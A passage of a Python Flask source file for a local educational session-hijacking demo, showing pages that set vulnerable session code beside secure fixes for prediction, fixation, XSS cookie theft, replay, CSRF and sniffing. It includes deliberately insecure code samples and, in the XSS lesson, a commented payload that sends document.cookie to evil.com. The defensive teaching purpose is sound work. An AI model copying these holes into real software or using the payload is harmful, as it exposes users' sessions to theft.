  <div style="margin-bottom:20px"><a href="/" class="text-muted" style="font-size:13px">← Home</a></div>
  <div class="section-title">⚖️ Side-by-Side Security Comparison</div>

  <div class="grid g2 mb16">{score_cards}</div>

  <div class="card mb16">
    <div class="card-header">
      <div class="card-title">📊 Feature Comparison Matrix</div>
    </div>
    <div style="overflow-x:auto">
    <table>
      <tr>
        <th style="min-width:180px">Feature</th>
        <th style="min-width:180px;color:var(--yellow)">⚠️ Vulnerable Implementation</th>
        <th style="min-width:160px;color:var(--red)">Risk</th>
        <th style="min-width:180px;color:var(--cyan)">✅ Secure Implementation</th>
        <th style="min-width:160px;color:var(--green)">Result</th>
      </tr>
      {table_rows}
    </table>
    </div>
  </div>

  <!-- Attack Success Rate -->
  <div class="card mb16">
    <div class="card-title">🎯 Attack Success Rate</div>
    <div class="grid g2 mt8">
      {"".join(f'''
      <div style="display:flex;flex-direction:column;gap:4px;padding:12px;background:var(--bg3);border-radius:8px">
        <div style="font-size:13px;font-weight:600">{attack}</div>
        <div style="display:flex;align-items:center;gap:12px;margin-top:4px">
          <div style="flex:1">
            <div style="font-size:11px;color:var(--red);margin-bottom:2px">Vulnerable: {vuln_rate}</div>
            <div class="score-bar"><div class="score-fill" style="width:{vuln_rate};background:var(--red)"></div></div>
          </div>
          <div style="flex:1">
            <div style="font-size:11px;color:var(--green);margin-bottom:2px">Secure: {sec_rate}</div>
            <div class="score-bar"><div class="score-fill" style="width:{sec_rate};background:var(--green)"></div></div>
          </div>
        </div>
      </div>''' for attack,vuln_rate,sec_rate in [
          ("Session Prediction","95%","0%"),
          ("Cookie Theft via XSS","100%","0%"),
          ("Session Fixation","100%","0%"),
          ("Token Replay","100%","0%"),
          ("CSRF Attack","100%","0%"),
          ("Brute Force","High (predictable)","Impossible (256-bit)"),
      ])}
    </div>
  </div>

  <!-- Code Comparison -->
  <div class="grid g2 mb16">
    <div class="card card-red">
      <div class="card-title text-red">❌ Vulnerable Session Code</div>
      <div class="terminal mt8" style="font-size:11px">
<span class="t-muted"># BAD: Predictable token</span>
<span class="t-red">token = f"SID_{{int(time.time())}}_{{counter}}"</span>

<span class="t-muted"># BAD: No cookie flags</span>
<span class="t-red">resp.set_cookie('SID', token,
    httponly=<span class="t-yellow">False</span>,
    secure=<span class="t-yellow">False</span>,
    samesite=<span class="t-yellow">None</span>)</span>

<span class="t-muted"># BAD: No IP binding</span>
<span class="t-red">session = sessions.get(token)  # no checks!</span>

<span class="t-muted"># BAD: No expiry</span>
<span class="t-red"># Token valid until server restart</span>

<span class="t-muted"># BAD: Accepts forced session ID</span>
<span class="t-red">if forced_sid:
    token = forced_sid  # fixation!</span>
      </div>
    </div>
    <div class="card card-green">
      <div class="card-title text-green">✅ Secure Session Code</div>
      <div class="terminal mt8" style="font-size:11px">
<span class="t-muted"># GOOD: Cryptographically random</span>
<span class="t-green">token = secrets.token_hex(32)  # 256 bits</span>

<span class="t-muted"># GOOD: All security flags set</span>
<span class="t-green">resp.set_cookie('SID', token,
    httponly=<span class="t-cyan">True</span>,
    secure=<span class="t-cyan">True</span>,
    samesite=<span class="t-cyan">'Strict'</span>,
    max_age=<span class="t-cyan">300</span>)</span>

<span class="t-muted"># GOOD: Validate IP + UA + expiry</span>
<span class="t-green">if s['ip'] != request.remote_addr:
    return None, 'ip_mismatch'</span>

<span class="t-muted"># GOOD: Invalidate old session on login</span>
<span class="t-green">secure_delete_session(old_token)
token = secrets.token_hex(32)  # fresh</span>
      </div>
    </div>
  </div>

  <div class="grid g2">
    <a href="/vuln/login" class="btn btn-red" style="justify-content:center;padding:16px">
      🔓 Try Vulnerable App</a>
    <a href="/secure/login" class="btn btn-green" style="justify-content:center;padding:16px">
      🔒 Try Secure App</a>
  </div>
</div>"""
    return page('Comparison', body, 'compare')


# ─────────────────────────────────────────────────────────────────
# LEARN PAGE
# ─────────────────────────────────────────────────────────────────
@app.route('/learn')
def learn():
    topics = [
        {
            'id':'prediction','icon':'🎰','color':'var(--red)','title':'Session Prediction',
            'severity':'CRITICAL','cvss':'9.1',
            'how':'Session tokens generated from predictable sources (timestamp, sequential counter, username hash) can be enumerated. An attacker requests the server, notes the token format, and iterates nearby values to find other active sessions.',
            'vuln_code':"""# VULNERABLE — predictable token
import time
counter = 1000
def create_session():
    global counter
    counter += 1
    return f"SID_{int(time.time())}_{counter}"
# Result: SID_1716000000_1001
# Attacker tries: SID_1716000000_1002, _1003…""",
            'secure_code':"""# SECURE — cryptographic randomness
import secrets
def create_session():
    return secrets.token_hex(32)
# Result: 6d8f3a9c1b2e4d7f0a5c8e1b3d6f9a2c…
# 2^256 possible values — brute force infeasible""",
            'defense':['Use Python secrets module (cryptographically secure PRNG)','Minimum 128 bits of entropy (256 recommended)','Never derive tokens from usernames, timestamps, or sequential counters','Log and alert on rapid sequential token requests (brute force detection)'],
        },
        {
            'id':'fixation','icon':'📌','color':'var(--yellow)','title':'Session Fixation',
            'severity':'HIGH','cvss':'8.1',
            'how':'Attacker sends victim a link containing a known session ID in the URL or form. If the server accepts this pre-supplied ID after login, the attacker knows the victim\'s session token without stealing it.',
            'vuln_code':"""# VULNERABLE — accepts attacker-supplied token
@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    # Attacker can supply ?sid=KNOWN_VALUE
    sid = request.args.get('sid') or generate_session()
    sessions[sid] = {'user': username}
    response.set_cookie('SID', sid)""",
            'secure_code':"""# SECURE — always issue fresh token on login
@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    # Destroy any existing session first
    old = request.cookies.get('SID')
    if old: del sessions[old]
    # Generate NEW token — never accept external
    token = secrets.token_hex(32)
    sessions[token] = {'user': username}
    response.set_cookie('SID', token, httponly=True)""",
            'defense':['Always regenerate session ID after successful login','Never accept session IDs from URL parameters or form fields','Invalidate the pre-login session on authentication','Use POST for login forms (harder to link-inject)'],
        },
        {
            'id':'xss','icon':'🍪','color':'var(--purple)','title':'XSS Cookie Theft',
            'severity':'CRITICAL','cvss':'9.3',
            'how':'If session cookies lack the HttpOnly flag, any JavaScript executing in the page context can read document.cookie and exfiltrate the token. XSS vulnerabilities (reflected, stored, DOM) are the delivery mechanism.',
            'vuln_code':"""# VULNERABLE — no HttpOnly flag
response.set_cookie('SID', token)
# httponly defaults to False!

# Attacker payload:
# <script>
#   new Image().src =
#     'http://evil.com/?c=' + document.cookie;
# </script>
# → Victim's SID sent to attacker server""",
            'secure_code':"""# SECURE — HttpOnly blocks JS access
response.set_cookie('SID', token,
    httponly=True,   # JS cannot read
    secure=True,     # HTTPS only
    samesite='Strict')

# Now in attacker's JS:
# document.cookie → ""  (empty!)
# fetch() to evil.com gets nothing useful""",
            'defense':['Always set HttpOnly=True on session cookies','Enable Content Security Policy (CSP) headers','Sanitize all user input — prevent XSS injection','Use secure templating engines with auto-escaping','Regular XSS scanning in CI/CD pipeline'],
        },
        {
            'id':'replay','icon':'🔁','color':'var(--orange)','title':'Session Token Replay',
            'severity':'HIGH','cvss':'8.8',
            'how':'A stolen token (via XSS, sniffing, shoulder-surfing, log exposure) is sent from the attacker\'s browser. Without IP or User-Agent binding, the server cannot distinguish the real user from the attacker.',
            'vuln_code':"""# VULNERABLE — no binding validation
def get_session(token):
    return sessions.get(token)
    # Accepts token from ANY IP, ANY browser
    # Stolen token = full account access
    # Valid indefinitely (no expiry)""",
            'secure_code':"""# SECURE — validate binding on every request
def get_session(token):
    s = sessions.get(token)
    if not s: return None, 'invalid'
    # Check expiry
    if time.time() - s['created'] > TTL:
        del sessions[token]
        return None, 'expired'
    # Check IP binding
    if s['ip'] != request.remote_addr:
        return None, 'ip_mismatch'
    # Check UA binding
    if s['ua'] != request.headers.get('User-Agent'):
        return None, 'ua_mismatch'
    return s, 'ok'""",
            'defense':['Bind session to client IP address','Bind session to User-Agent string','Set short session TTL (5-30 min idle timeout)','Implement absolute session expiry (e.g. 8 hours max)','Rotate token on privilege escalation'],
        },
        {
            'id':'csrf','icon':'🔑','color':'var(--blue)','title':'Cross-Site Request Forgery',
            'severity':'HIGH','cvss':'8.0',
            'how':'A malicious site sends authenticated requests to the target app using the victim\'s cookies. Without CSRF tokens, the server cannot tell if the request was intentional. SameSite=None and missing CSRF tokens enable this.',
            'vuln_code':"""# VULNERABLE — no CSRF protection
@app.route('/transfer', methods=['POST'])
def transfer():
    token = request.cookies.get('SID')
    if get_session(token):
        amount = request.form['amount']
        to = request.form['to']
        do_transfer(amount, to)  # No CSRF check!

# Attacker's site:
# <form action="http://bank.com/transfer"
#       method="POST">
#   <input name="amount" value="10000">
#   <input name="to" value="attacker">""",
            'secure_code':"""# SECURE — CSRF token validation
@app.route('/transfer', methods=['POST'])
def transfer():
    token = request.cookies.get('SID')
    sess, _ = get_session(token)
    # Validate CSRF token on every mutation
    submitted = request.form.get('csrf_token')
    if submitted != sess['csrf']:
        abort(403)  # CSRF attack blocked!
    do_transfer(...)

# In every form:
# <input type="hidden" name="csrf_token"
#        value="{{ session.csrf }}">""",
            'defense':['Include CSRF token in every state-changing form','Validate CSRF token server-side before processing','Use SameSite=Strict cookie attribute','Check Origin/Referer headers as secondary defense','Use the Synchronizer Token Pattern or Double Submit Cookie'],
        },
        {
            'id':'sniffing','icon':'🕵️','color':'var(--cyan)','title':'Network Sniffing',
            'severity':'HIGH','cvss':'7.5',
            'how':'Without the Secure cookie flag and HTTPS, session tokens are transmitted in plaintext over the network. Anyone on the same Wi-Fi (café, hotel) or a network path can read the cookie from HTTP traffic.',
            'vuln_code':"""# VULNERABLE — no Secure flag
response.set_cookie('SID', token)
# Transmitted as:
# Cookie: SID=mysecrettoken123

# Over HTTP (Wireshark capture):
# GET /dashboard HTTP/1.1
# Host: bank.com
# Cookie: SID=mysecrettoken123  ← visible!""",
            'secure_code':"""# SECURE — Secure flag + HSTS
response.set_cookie('SID', token,
    secure=True)   # HTTPS only

# Force HTTPS with HSTS header:
response.headers['Strict-Transport-Security'] = \
    'max-age=31536000; includeSubDomains'

# Now cookie only ever sent over TLS:
# GET /dashboard HTTP/2
# [TLS encrypted — cookie not visible]""",
            'defense':['Always use HTTPS in production','Set Secure=True on all session cookies','Add HSTS header to force HTTPS','Use HTTPS redirect middleware','Enable HSTS preloading for maximum protection'],
        },
    ]

    cards = ''
    for t in topics:
        cards += f"""
<div class="card mb16" id="{t['id']}">
  <div class="card-header">
    <div class="card-title" style="font-size:16px">
      <span style="font-size:24px">{t['icon']}</span>
      {t['title']}
      <span class="badge b-red" style="margin-left:8px">{t['severity']}</span>
      <span class="badge b-yellow" style="margin-left:4px">CVSS {t['cvss']}</span>
    </div>
  </div>

  <p style="font-size:13px;color:var(--muted);line-height:1.7;margin-bottom:16px">{t['how']}</p>

  <div class="grid g2">
    <div>
      <div style="font-size:12px;font-weight:600;color:var(--red);margin-bottom:6px">❌ Vulnerable Code</div>
      <div class="terminal" style="font-size:11px">{t['vuln_code']}</div>
    </div>
    <div>
      <div style="font-size:12px;font-weight:600;color:var(--green);margin-bottom:6px">✅ Secure Code</div>
      <div class="terminal" style="font-size:11px">{t['secure_code']}</div>
    </div>
  </div>

  <div style="margin-top:14px;padding:12px;background:var(--bg3);border-radius:8px;
    border-left:3px solid {t['color']}">
    <div style="font-size:12px;font-weight:600;color:{t['color']};margin-bottom:8px">🛡️ Defenses</div>
    <ul style="font-size:12px;color:var(--muted);padding-left:16px;line-height:2">
      {"".join(f"<li>{d}</li>" for d in t['defense'])}
    </ul>
  </div>
</div>"""

    body = f"""
<div class="page">
  <div style="margin-bottom:20px"><a href="/" class="text-muted" style="font-size:13px">← Home</a></div>
  <div class="section-title">📖 Session Security — In Depth</div>

  <div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:20px">
    {"".join(f'<a href="#{t["id"]}" class="btn btn-ghost btn-sm">{t["icon"]} {t["title"]}</a>' for t in topics)}
  </div>

  {cards}

  <!-- OWASP Reference -->
  <div class="card card-blue">
    <div class="card-title">📚 Further Reading — OWASP References</div>
    <div class="grid g2 mt8">
      {"".join(f'<div style="padding:10px;background:var(--bg3);border-radius:6px;font-size:12px"><strong style="color:var(--cyan)">{name}</strong><br><span style="color:var(--muted)">{desc}</span></div>' for name,desc in [
          ("OWASP A07 — Identification & Authentication Failures","Session management flaws, weak credentials, missing MFA"),
          ("OWASP Testing Guide — OTG-SESS","Full session management testing methodology"),
          ("CWE-384 — Session Fixation","Improper session token assignment"),
          ("CWE-614 — Sensitive Cookie Without Secure","Cookie without Secure flag"),
          ("CWE-1004 — Sensitive Cookie Without HttpOnly","Cookie accessible to scripts"),
          ("RFC 6265 — HTTP State Management","Formal cookie specification"),
      ])}
    </div>
  </div>
</div>"""
    return page('Learn', body, 'learn')

# ─────────────────────────────────────────────────────────────────
# API — LIVE LOG FEED
# ─────────────────────────────────────────────────────────────────
@app.route('/api/logs')
def api_logs():
    return jsonify(ATTACK_LOG[-30:])

@app.route('/api/sessions')
def api_sessions():
    out = []
    for tok, s in VULN_SESSIONS.items():
        out.append({'token': tok[:20]+'…', 'user': s['user'],
                    'age': int(time.time()-s['created'])})
    return jsonify({'vuln': out, 'secure_count': len(SECURE_SESSIONS)})

# ─────────────────────────────────────────────────────────────────
# ERROR HANDLERS
# ─────────────────────────────────────────────────────────────────
@app.errorhandler(404)
def e404(e):
    return page('404', '<div class="page" style="text-align:center;padding:80px"><div style="font-size:60px">🔍</div><h2 style="margin:16px 0">Page Not Found</h2><a href="/" class="btn btn-ghost">← Home</a></div>'), 404

# ─────────────────────────────────────────────────────────────────
# BANNER & MAIN
# ─────────────────────────────────────────────────────────────────
BANNER = r"""
╔══════════════════════════════════════════════════════════════════════╗
║                                                                      ║
║   ███████╗███████╗███████╗███████╗██╗ ██████╗ ███╗  ██╗            ║
║   ██╔════╝██╔════╝██╔════╝██╔════╝██║██╔═══██╗████╗ ██║            ║
║   ███████╗█████╗  ███████╗███████╗██║██║   ██║██╔██╗██║            ║
║   ╚════██║██╔══╝  ╚════██║╚════██║██║██║   ██║██║╚████║            ║
║   ███████║███████╗███████║███████║██║╚██████╔╝██║ ╚███║            ║
║   ╚══════╝╚══════╝╚══════╝╚══════╝╚═╝ ╚═════╝ ╚═╝  ╚══╝            ║
║                   H I J A C K I N G   D E M O                      ║
║                                                                      ║
║   Author  : Karanam Shrivasta                                        ║
║   Version : 1.0.0   |   Local Educational Tool                      ║
║   Purpose : Demonstrate session attack vectors & defenses           ║
║                                                                      ║
╠══════════════════════════════════════════════════════════════════════╣
║  ⚠️  DISCLAIMER: FOR LOCAL / EDUCATIONAL USE ONLY                   ║
║     Do not deploy on a network or use against systems               ║
║     you do not own. Karanam Shrivasta accepts no liability.         ║
╠══════════════════════════════════════════════════════════════════════╣
║  Attack vectors demonstrated:                                        ║
║   ☠️  Session Prediction (weak entropy brute-force)                 ║
║   📌 Session Fixation (attacker-controlled token)                   ║
║   🍪 XSS Cookie Theft (missing HttpOnly)                            ║
║   🔁 Token Replay (no IP/UA binding)                                ║
║   🔑 CSRF Attacks (missing SameSite + CSRF token)                   ║
║   🕵️  Network Sniffing (missing Secure flag)                        ║
╠══════════════════════════════════════════════════════════════════════╣
"""

def print_banner(host, port):
    print(BANNER)
    print(f"  🌐  Open in browser : http://127.0.0.1:{port}")
    print(f"  🔓  Vulnerable App  : http://127.0.0.1:{port}/vuln/login")
    print(f"  ☠️   Attack Console  : http://127.0.0.1:{port}/attacker")
    print(f"  🔒  Secure App      : http://127.0.0.1:{port}/secure/login")
    print(f"  📖  Learn           : http://127.0.0.1:{port}/learn")
    print(f"\n  Demo accounts: alice/alice123  bob/bob456  charlie/charlie789")
    print(f"  {'─'*56}")
    print(f"  Press Ctrl+C to stop\n")

if __name__ == '__main__':
    import argparse
    p = argparse.ArgumentParser(description='Session Hijacking Demo — Local Educational Tool')
    p.add_argument('--port',      default=5000, type=int)
    p.add_argument('--host',      default='127.0.0.1')
    p.add_argument('--no-banner', action='store_true')
    args = p.parse_args()

    init_db()
    if not args.no_banner:
        print_banner(args.host, args.port)

    app.run(host=args.host, port=args.port, debug=False, use_reloader=False)
